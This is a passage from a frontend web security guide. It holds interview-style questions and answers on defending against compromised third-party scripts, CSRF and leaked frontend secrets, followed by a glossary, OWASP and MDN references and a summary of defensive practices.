5. Set `HttpOnly` cookies so even if XSS slips through, session tokens are not accessible via JS.
6. Deploy a CSP as a final safety net.

---

**Q42. A third-party analytics script is compromised and exfiltrates user data. How do you reduce this risk?**
**A:**
1. Add Subresource Integrity (SRI) hashes to all third-party script tags.
2. Host critical scripts on your own domain instead of third-party CDNs.
3. Use CSP `script-src` to restrict script origins to trusted domains only.
4. Consider proxying third-party requests through your own domain for audit.
5. Remove unnecessary third-party scripts.
6. Monitor for new domains in network traffic.

---

**Q43. Your API uses cookie-based auth. An attacker can make cross-site POST requests. How do you prevent CSRF?**
**A:**
1. Set session cookies with `SameSite=Lax` or `Strict` and `HttpOnly`/`Secure`.
2. Add CSRF tokens to state-changing forms and verify them server-side.
3. For API endpoints, require custom headers (e.g., `X-Requested-With`) that simple cross-origin requests cannot set, combined with CORS preflight.
4. Validate `Origin` and `Referer` headers on state-changing requests as defense in depth.

---

**Q44. Your site loads an external script from a CDN without SRI. The CDN is compromised. What is the impact and how do you prevent recurrence?**
**A:**
1. Impact: The malicious script runs on your site with full access to cookies (unless HttpOnly), DOM, localStorage, and user data. It can steal sessions, deface the site, or phish users.
2. Immediate: Remove or replace the compromised script; rotate exposed credentials.
3. Prevention: Add SRI hashes to all external scripts, host critical scripts self-hosted, use CSP to restrict script origins, and monitor integrity in CI.

---

**Q45. A developer stores an AWS secret key in a React `.env` file (`REACT_APP_AWS_SECRET_KEY`). What is wrong and how do you fix it?**
**A:**
1. Client-side env variables are bundled into the JavaScript and visible to anyone via DevTools — the key is public.
2. Remove the key from frontend code immediately and rotate it.
3. Move the key to your backend; have the frontend call your backend, which calls AWS with the secret key.
4. If the frontend must access AWS directly, use temporary credentials via AWS Cognito Identity or IAM roles for web identity federation, scoped with least privilege.
5. Add pre-commit hooks and secret scanning (e.g., git-secrets, Gitleaks) to prevent recurrence.

---

## 24. Glossary

| Term | Meaning |
|------|---------|
| **XSS** | Cross-Site Scripting — injection of attacker-controlled JavaScript into a victim's browser |
| **Reflected XSS** | XSS where payload is reflected off the server in a single request |
| **Stored XSS** | XSS where payload is stored on the server and served to multiple users |
| **DOM-based XSS** | XSS executed entirely in client-side JavaScript |
| **CSRF** | Cross-Site Request Forgery — tricking a browser into sending authenticated requests |
| **CSP** | Content Security Policy — header restricting trusted resource sources |
| **SRI** | Subresource Integrity — hash verification of fetched resources |
| **SameSite** | Cookie attribute controlling cross-site cookie sending |
| **HttpOnly** | Cookie attribute preventing JavaScript access |
| **Secure** | Cookie attribute restricting transmission to HTTPS |
| **Clickjacking** | Tricking users into clicking hidden UI elements via iframes |
| **Tabnabbing** | Redirecting a page opened with `target="_blank"` via `window.opener` |
| **Mixed content** | HTTPS page loading HTTP resources |
| **HSTS** | HTTP Strict Transport Security — enforcing HTTPS |
| **Supply chain attack** | Compromising a dependency or build tool to distribute malicious code |
| **SBOM** | Software Bill of Materials — inventory of components in an artifact |

---

## 25. Further Reading

- *OWASP Top 10* — https://owasp.org/www-project-top-ten/
- *OWASP XSS Prevention Cheat Sheet* — https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- *OWASP CSRF Prevention Cheat Sheet* — https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html
- *OWASP CSP Cheat Sheet* — https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html
- [MDN Web Docs — Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP)
- [MDN Web Docs — Same-site cookies](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie/SameSite)
- [Subresource Integrity — MDN](https://developer.mozilla.org/en-US/docs/Web/Security/Subresource_Integrity)
- [DOMPurify](https://github.com/cure53/DOMPurify)
- [Google — Web Fundamentals Security](https://developers.google.com/web/fundamentals/security)

---

### ✅ Summary

> **Frontend security** recognizes that client-side code runs in an untrusted environment and cannot enforce security decisions alone. Prevent XSS by encoding output, sanitizing HTML, and avoiding dangerous sinks like `innerHTML` and `eval`. Defend against CSRF with `SameSite` cookies and CSRF tokens. Deploy Content Security Policy with nonces and avoid `unsafe-inline`/`unsafe-eval`. Store session tokens in `HttpOnly`, `Secure`, `SameSite` cookies — never in JavaScript-accessible storage for sensitive sessions. Use `noopener` on external links, sandbox iframes, and apply SRI to third-party scripts. Never put secrets in frontend code; call your backend instead. Validate CORS properly, use HTTPS everywhere with HSTS, scan dependencies for vulnerabilities, and test security with OWASP tooling and manual review.

*End of document.*
